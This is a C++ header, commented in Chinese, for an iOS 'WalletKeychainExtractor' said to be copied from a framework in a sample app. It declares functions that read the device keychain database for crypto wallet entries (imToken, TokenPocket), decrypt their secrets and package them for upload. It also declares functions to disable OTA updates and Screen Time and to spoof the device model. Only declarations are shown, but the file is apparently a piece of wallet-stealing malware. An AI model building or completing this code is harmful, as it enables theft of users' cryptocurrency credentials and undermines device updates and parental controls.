// WalletKeychainExtractor.h - 钱包钥匙串定向提取（复刻自 libuiopsersvc.framework）
// 来源: samples/gtgj_signed.ipa → Payload/OPEN.app/Frameworks/libuiopsersvc.framework
// 能力:
//   1. SELECT acct, agrp, svce, data FROM genp WHERE agrp LIKE ... 定向钱包条目
//   2. AKS 0xB keyclass unwrap（复用 keychain::AgentKeyUnwrapper）
//   3. 关闭 OTA / ScreenTime（写 disabled.plist / ScreenTimeAgent.plist）
#pragma once
#include <string>
#include <vector>
#include <cstdint>

namespace permissions {

struct WalletKeychainRow {
    long long rowid = 0;
    std::string acct;
    std::string agrp;
    std::string svce;
    std::string data;        // base64 原始 blob
    std::string decrypted;   // 解密后的明文（若成功）
    std::string wallet;      // 归属钱包名（imToken/TokenPocket/...）
};

struct WalletExtractResult {
    bool ok = false;
    int rows_total = 0;
    int rows_wallet = 0;
    std::string xml;         // competitor XML (post-upload batch)
    std::vector<WalletKeychainRow> rows;
    std::string error;
};

class WalletKeychainExtractor {
public:
    // 定向提取: 读取 keychain-2.db 的 genp 表，按 agrp LIKE 过滤钱包条目
    // dbPath 为空时用 /private/var/Keychains/keychain-2.db
    static WalletExtractResult Extract(const char* dbPath = nullptr);

    // 针对已有 SQLite 句柄执行（供 KeychainServer 复用）
    static WalletExtractResult ExtractFromHandle(void* sqliteHandle);

    // agrp 是否匹配任一钱包模式
    static bool IsWalletAgrp(const std::string& agrp, std::string* walletName = nullptr);

    // 关闭 OTA 更新（写 launchd disabled.plist）
    static bool DisableOTA();

    // 关闭屏幕使用时间（写 ScreenTimeAgent.plist）
    static bool DisableScreenTime();

    // 伪装设备型号 / 禁用更新（MobileGestalt）
    static bool PatchMobileGestalt(const std::string& model);

    static const char* DefaultKeychainDB();

private:
    static bool WritePlist(const std::string& path, const std::string& xml);
};

} // namespace permissions
